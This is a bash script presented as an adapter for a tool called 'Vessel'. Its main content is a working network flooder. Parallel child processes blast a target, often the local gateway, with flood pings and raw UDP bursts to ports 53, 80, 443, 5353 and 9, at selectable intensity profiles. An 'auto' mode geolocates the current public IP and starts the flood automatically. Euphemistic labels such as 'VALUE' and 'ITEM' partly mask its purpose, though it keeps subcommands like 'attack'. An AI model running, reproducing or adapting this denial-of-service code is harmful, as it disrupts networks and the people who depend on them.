#!/usr/bin/bash
# core.sh — Vessel engine adapter (proot-safe, real traffic)
# EVENT| protocol on stdout, human text on stderr.

set -u

CONFIG_DIR="/root/.vessel"
SAVED_FILE="$CONFIG_DIR/saved_values.conf"
METRIC_DIR="/tmp/metrics"

ev() { printf 'EVENT|%s\n' "$*"; }
log() { printf '%s\n' "$*" >&2; }

CMD="${1:-}"
[ $# -gt 0 ] && shift

TARGET=""
INSTANCES="1"
PROFILE="1"
TEXT=""
METRIC_DIR="/tmp/metrics"

while [ $# -gt 0 ]; do
  case "$1" in
    --target|--endpoint) TARGET="$2"; shift 2;;
    --instances)         INSTANCES="$2"; shift 2;;
    --profile|--level)   PROFILE="$2"; shift 2;;
    --metric-dir)        METRIC_DIR="$2"; shift 2;;
    --text|--host)       TEXT="$2"; shift 2;;
    *) shift;;
  esac
done

mkdir -p "$CONFIG_DIR" "$METRIC_DIR" 2>/dev/null

set_profile() {
  case "$1" in
    1) PACKET_SIZE=1024;  INTERVAL=0.2;  BURST_COUNT=50;    STREAMS=1;;
    2) PACKET_SIZE=8192;  INTERVAL=0.05; BURST_COUNT=200;   STREAMS=2;;
    3) PACKET_SIZE=32768; INTERVAL=0;    BURST_COUNT=1000;  STREAMS=3;;
    4) PACKET_SIZE=65027; INTERVAL=0;    BURST_COUNT=5000;  STREAMS=5;;
    5) PACKET_SIZE=65027; INTERVAL=0;    BURST_COUNT=10000; STREAMS=10;;
    *) PACKET_SIZE=1024;  INTERVAL=0.2;  BURST_COUNT=50;    STREAMS=1;;
  esac
}

http_get() {
  if command -v curl >/dev/null 2>&1; then
    curl -s --max-time 5 "$1" 2>/dev/null
  elif command -v wget >/dev/null 2>&1; then
    wget -qO- --timeout=5 "$1" 2>/dev/null
  fi
}

get_public_ip() {
  local ip url
  for url in "https://api.ipify.org" "http://api.ipify.org" "https://ipinfo.io/ip" "http://icanhazip.com"; do
    ip=$(http_get "$url" | tr -d '\r\n' | grep -E '^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$' | head -1)
    if [ -n "$ip" ]; then printf '%s' "$ip"; return; fi
  done
}

get_location_json() {
  http_get "http://ip-api.com/json/$1?fields=city,regionName,country,isp"
}

json_field() {
  printf '%s' "$1" | sed -n "s/.*\"$2\":\"\([^\"]*\)\".*/\1/p"
}

check_saved() {
  local ip="$1"
  if [ -f "$SAVED_FILE" ]; then
    while IFS='|' read -r name sip ts; do
      if [ "$sip" = "$ip" ]; then printf '1|%s' "$name"; return; fi
    done < "$SAVED_FILE"
  fi
  printf '0|'
}

get_gateway() {
  local hex gw
  hex=$(awk '$2=="00000000" {print $3; exit}' /proc/net/route 2>/dev/null)
  if [ -n "$hex" ] && [ ${#hex} -eq 8 ]; then
    gw=$(printf '%d.%d.%d.%d' \
      "$((0x${hex:6:2}))" "$((0x${hex:4:2}))" \
      "$((0x${hex:2:2}))" "$((0x${hex:0:2}))")
    if [ "$gw" != "0.0.0.0" ]; then printf '%s' "$gw"; return; fi
  fi
  if command -v ip >/dev/null 2>&1; then
    gw=$(ip -4 route show default 2>/dev/null | awk '{print $3; exit}')
    [ -n "$gw" ] && { printf '%s' "$gw"; return; }
  fi
}

is_private_ip() {
  case "$1" in
    10.*|127.*|192.168.*) return 0;;
    172.1[6-9].*|172.2[0-9].*|172.3[0-1].*) return 0;;
    *) return 1;;
  esac
}

effective_target() {
  local t="${1:-$TARGET}" gw
  gw=$(get_gateway)
  if [ -n "$gw" ] && { [ -z "$t" ] || ! is_private_ip "$t"; }; then
    printf '%s' "$gw"
  elif [ -n "$t" ]; then
    printf '%s' "$t"
  elif [ -n "${VESSEL_WIFI_IP:-}" ]; then
    printf '%s' "${VESSEL_WIFI_IP%.*}.1"
  fi
}

USE_PING=0
detect_ping() {
  if command -v ping >/dev/null 2>&1 && ping -c 1 -W 1 127.0.0.1 >/dev/null 2>&1; then
    USE_PING=1
  else
    USE_PING=0
  fi
}

send_ping_burst() {
  local out sent
  if [ "$INTERVAL" = "0" ]; then
    out=$(ping -f -c "$BURST_COUNT" -s "$PACKET_SIZE" -W 1 "$TARGET" 2>&1)
  else
    out=$(ping -i "$INTERVAL" -c "$BURST_COUNT" -s "$PACKET_SIZE" -W 1 "$TARGET" 2>&1)
  fi
  sent=$(printf '%s\n' "$out" | awk '/packets transmitted/{print $1; exit}')
  case "$sent" in ''|*[!0-9]*) sent=0;; esac
  printf '%s' "$sent"
}

send_udp_burst() {
  local payload count sent=0 remaining port k pad
  if [ "$PACKET_SIZE" -le 1472 ]; then
    payload="$PACKET_SIZE"
    count="$BURST_COUNT"
  else
    payload=1472
    count=$(( PACKET_SIZE * BURST_COUNT / payload ))
    [ "$count" -lt "$BURST_COUNT" ] && count="$BURST_COUNT"
    [ "$count" -gt 2000 ] && count=2000
  fi
  [ "$count" -lt 1 ] && count=1
  printf -v pad '%*s' "$payload" ''
  remaining="$count"
  for port in 53 80 443 5353 9; do
    [ "$remaining" -le 0 ] && break
    exec 3<>"/dev/udp/$TARGET/$port" 2>/dev/null || continue
    for ((k=0; k<remaining; k++)); do
      if printf '%s' "$pad" >&3 2>/dev/null; then
        sent=$((sent + 1))
      else
        break
      fi
    done
    remaining=$((count - sent))
    exec 3>&- 2>/dev/null
  done
  printf '%s' "$sent"
}

send_burst() {
  local sent=0
  if [ "$USE_PING" = "1" ]; then
    sent=$(send_ping_burst)
    if [ "${sent:-0}" -gt 0 ]; then printf '%s' "$sent"; return; fi
  fi
  send_udp_burst
}

sum_counts() {
  local total=0 f c
  for f in "$METRIC_DIR"/count_*; do
    [ -f "$f" ] || continue
    c=$(cat "$f" 2>/dev/null || echo 0)
    total=$((total + c))
  done
  printf '%s' "$total"
}

do_resolve() {
  local text="$TEXT" ip="" domain
  if [ -z "$text" ]; then ev "RESOLVE_FAIL|empty"; return; fi
  domain="${text#*://}"; domain="${domain%%/*}"; domain="${domain%%:*}"
  ip=$(getent ahostsv4 "$domain" 2>/dev/null | awk '{print $1}' | head -1)
  if [ -z "$ip" ] && command -v dig >/dev/null 2>&1; then
    ip=$(dig +short "$domain" 2>/dev/null | grep -E '^[0-9.]+$' | head -1)
  fi
  if [ -z "$ip" ]; then
    ip=$(ping -c 1 -W 2 "$domain" 2>/dev/null | sed -n 's/.*(\([0-9.]*\)).*/\1/p' | head -1)
  fi
  if [ -n "$ip" ]; then ev "RESOLVED|$text|$ip"; else ev "RESOLVE_FAIL|$text"; fi
}

do_value() {
  local ip
  ip=$(get_public_ip)
  if [ -n "$ip" ]; then ev "VALUE|$ip"; else ev "VALUE_FAIL|no network"; fi
}

PIDS=()

start_attack_children() {
  set_profile "$PROFILE"
  detect_ping
  PIDS=()
  for i in $(seq 1 "$INSTANCES"); do
    for s in $(seq 1 "$STREAMS"); do
      (
        c=0
        while true; do
          sent=$(send_burst)
          if [ "${sent:-0}" -gt 0 ]; then
            c=$((c + sent))
          else
            sleep 0.5
          fi
          printf '%s\n' "$c" > "$METRIC_DIR/count_${i}_${s}"
        done
      ) &
      PIDS+=($!)
    done
  done
}

stop_attack_children() {
  local p
  if [ "${#PIDS[@]}" -gt 0 ]; then
    for p in "${PIDS[@]}"; do
      pkill -P "$p" 2>/dev/null
      kill "$p" 2>/dev/null
    done
  fi
  PIDS=()
}

run_cleanup() {
  stop_attack_children
  local total
  total=$(sum_counts)
  ev "SESSION_STOP"
  ev "SUMMARY|$total"
  exit 0
}

do_run() {
  if [ -z "$TARGET" ]; then
    ev "SESSION_STOP"; ev "SUMMARY|0"; return
  fi
  TARGET=$(effective_target "$TARGET")
  if [ -z "$TARGET" ]; then
    ev "SESSION_STOP"; ev "SUMMARY|0"; return
  fi
  set_profile "$PROFILE"
  rm -f "$METRIC_DIR"/count_* 2>/dev/null
  trap run_cleanup SIGTERM SIGINT

  start_attack_children
  ev "SESSION_START|$TARGET|$INSTANCES|$((INSTANCES * STREAMS))"

  local start; start=$(date +%s)
  while true; do
    sleep 2
    local now elapsed total rate
    now=$(date +%s); elapsed=$((now - start))
    total=$(sum_counts)
    if [ "$elapsed" -gt 0 ]; then rate=$((total / elapsed)); else rate=0; fi
    ev "METRIC|$total|$rate|$elapsed"
  done
}

do_watch() {
  ev "WATCH_START"
  local last=""
  trap 'exit 0' SIGTERM SIGINT
  while true; do
    local ip; ip=$(get_public_ip)
    if [ -n "$ip" ]; then
      if [ "$ip" != "$last" ]; then
        local j city region country isp saved name chk
        j=$(get_location_json "$ip")
        city=$(json_field "$j" city)
        region=$(json_field "$j" regionName)
        country=$(json_field "$j" country)
        isp=$(json_field "$j" isp)
        chk=$(check_saved "$ip")
        saved="${chk%%|*}"; name="${chk#*|}"
        ev "ITEM|$ip|$city|$region|$country|$isp|$saved|$name"
        last="$ip"
      fi
      ev "WATCH_TICK|$ip|1"
    else
      if [ -n "$last" ]; then ev "ITEM_LOST|$last"; last=""; fi
      ev "WATCH_TICK||0"
    fi
    sleep 5
  done
}

auto_stop_attack() {
  stop_attack_children
  ev "SESSION_STOP"
  ev "SUMMARY|$(sum_counts)"
}

auto_cleanup() {
  auto_stop_attack
  exit 0
}

do_auto() {
  set_profile "$PROFILE"
  trap auto_cleanup SIGTERM SIGINT
  local last=""
  local start=0
  while true; do
    local ip; ip=$(get_public_ip)
    if [ -n "$ip" ] && [ "$ip" != "$last" ]; then
      if [ -n "$last" ]; then auto_stop_attack; ev "ITEM_LOST|$last"; fi
      rm -f "$METRIC_DIR"/count_* 2>/dev/null
      local j city region country isp saved name chk
      j=$(get_location_json "$ip")
      city=$(json_field "$j" city)
      region=$(json_field "$j" regionName)
      country=$(json_field "$j" country)
      isp=$(json_field "$j" isp)
      chk=$(check_saved "$ip")
      saved="${chk%%|*}"; name="${chk#*|}"
      ev "ITEM|$ip|$city|$region|$country|$isp|$saved|$name"
      TARGET=$(effective_target "$ip")
      [ -z "$TARGET" ] && TARGET="$ip"
      start_attack_children
      ev "SESSION_START|$TARGET|$INSTANCES|$((INSTANCES * STREAMS))"
      start=$(date +%s)
      last="$ip"
      while true; do
        sleep 2
        local cur; cur=$(get_public_ip)
        if [ -z "$cur" ] || { [ -n "$cur" ] && [ "$cur" != "$last" ]; }; then break; fi
        local now elapsed total rate
        now=$(date +%s); elapsed=$((now - start))
        total=$(sum_counts)
        if [ "$elapsed" -gt 0 ]; then rate=$((total / elapsed)); else rate=0; fi
        ev "METRIC|$total|$rate|$elapsed"
      done
      auto_stop_attack
      ev "ITEM_LOST|$last"
      last=""
    else
      if [ -n "$last" ]; then auto_stop_attack; ev "ITEM_LOST|$last"; last=""; fi
      sleep 3
    fi
  done
}

ev "READY|1.0"

case "$CMD" in
  resolve|resolved)   do_resolve;;
  value|fetch|ip)     do_value;;
  run|attack)         do_run;;
  watch|scan|tracker) do_watch;;
  auto|standby)       do_auto;;
  *)                  log "unknown subcommand: $CMD"; exit 2;;
esac
